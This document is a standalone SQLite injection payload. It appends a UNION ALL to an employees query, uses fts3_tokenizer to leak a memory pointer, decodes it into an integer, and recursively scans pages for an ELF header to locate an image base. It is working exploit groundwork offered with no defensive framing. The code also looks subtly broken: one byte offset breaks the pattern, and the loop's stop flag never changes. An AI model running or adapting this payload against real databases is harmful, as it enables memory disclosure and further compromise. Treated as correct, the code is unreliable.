SELECT id, name, description, department FROM employees WHERE name= 'Alice' 

UNION ALL 

SELECT u64_leak, image_base, iter, NULL
FROM (
    WITH RECURSIVE
    seed AS (
        SELECT (
            ((instr('0123456789ABCDEF', substr(leak, -1, 1)) -1) * (1 << 0)) +
            ((instr('0123456789ABCDEF', substr(leak, -2, 1)) -1) * (1 << 4)) +
            ((instr('0123456789ABCDEF', substr(leak, -3, 1)) -1) * (1 << 8)) +
            ((instr('0123456789ABCDEF', substr(leak, -4, 1)) -1) * (1 << 12)) +
            ((instr('0123456789ABCDEF', substr(leak, -5, 1)) -1) * (1 << 16)) +
            ((instr('0123456789ABCDEF', substr(leak, -6, 1)) -1) * (1 << 20)) +
            ((instr('0123456789ABCDEF', substr(leak, -7, 1)) -1) * (1 << 24)) +
            ((instr('0123456789ABCDEF', substr(leak, -8, 1)) -1) * (1 << 28)) +
            ((instr('0123456789ABCDEF', substr(leak, -9, 1)) -1) * (1 << 32)) +
            ((instr('0123456789ABCDEF', substr(leak, -10, 1)) -1) * (1 << 36)) +
            ((instr('0123456789ABCDEF', substr(leak, -11, 1)) -1) * (1 << 40)) +
            ((instr('0123456789ABCDEF', substr(leak, -12, 1)) -1) * (1 << 44)) +
            ((instr('0123456789ABCDEF', substr(leak, -13, 1)) -1) * (1 << 48)) +
            ((instr('0123456789ABCDEF', substr(leak, -14, 1)) -1) * (1 << 52)) +
            ((instr('0123456789ABCDEF', substr(leak, -15, 1)) -1) * (1 << 56)) +
            ((instr('0123456789ABCDEF', substr(leak, -16, 1)) -1) * (1 << 60))
        ) as u64_leak
        FROM (
            SELECT (
                substr(hex_value, -2, 2)
                || substr(hex_value, -4, 2)
                || substr(hex_value, -6, 2)
                || substr(hex_value, -8, 2)
                || substr(hex_value, -10, 2)
                || substr(hex_value, -12, 2)
                || substr(hex_value, -14, 2)
                || substr(hex_value, -16, 2)
                ) AS leak
                FROM (
                    SELECT hex(fts3_tokenizer('simple')) AS hex_value
                ) as encoded
            ) as reversed
        ),
    
    memory_scanner(u64_leak, image_base, magic, extra, iter) AS (
        SELECT u64_leak, u64_leak, 0, NULL, 0 FROM seed

        UNION ALL

        SELECT u64_leak, (image_base - 4096), 0,
        CASE 
            WHEN (
                SELECT hex(fts3_tokenizer('simple', unhex(
                    substr(printf('%016x', (image_base - 4096)), 15, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 13, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 11, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 8, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 7, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 5, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 3, 2) ||
                    substr(printf('%016x', (image_base - 4096)), 1, 2)
                ))) 
            ) LIKE '7F454C46%' THEN 1 
            ELSE 0 
        END, iter -- the one difference
        FROM memory_scanner
        WHERE magic = 0 AND image_base > (u64_leak - 20971529)
    )
    SELECT u64_leak, image_base, iter FROM memory_scanner
)
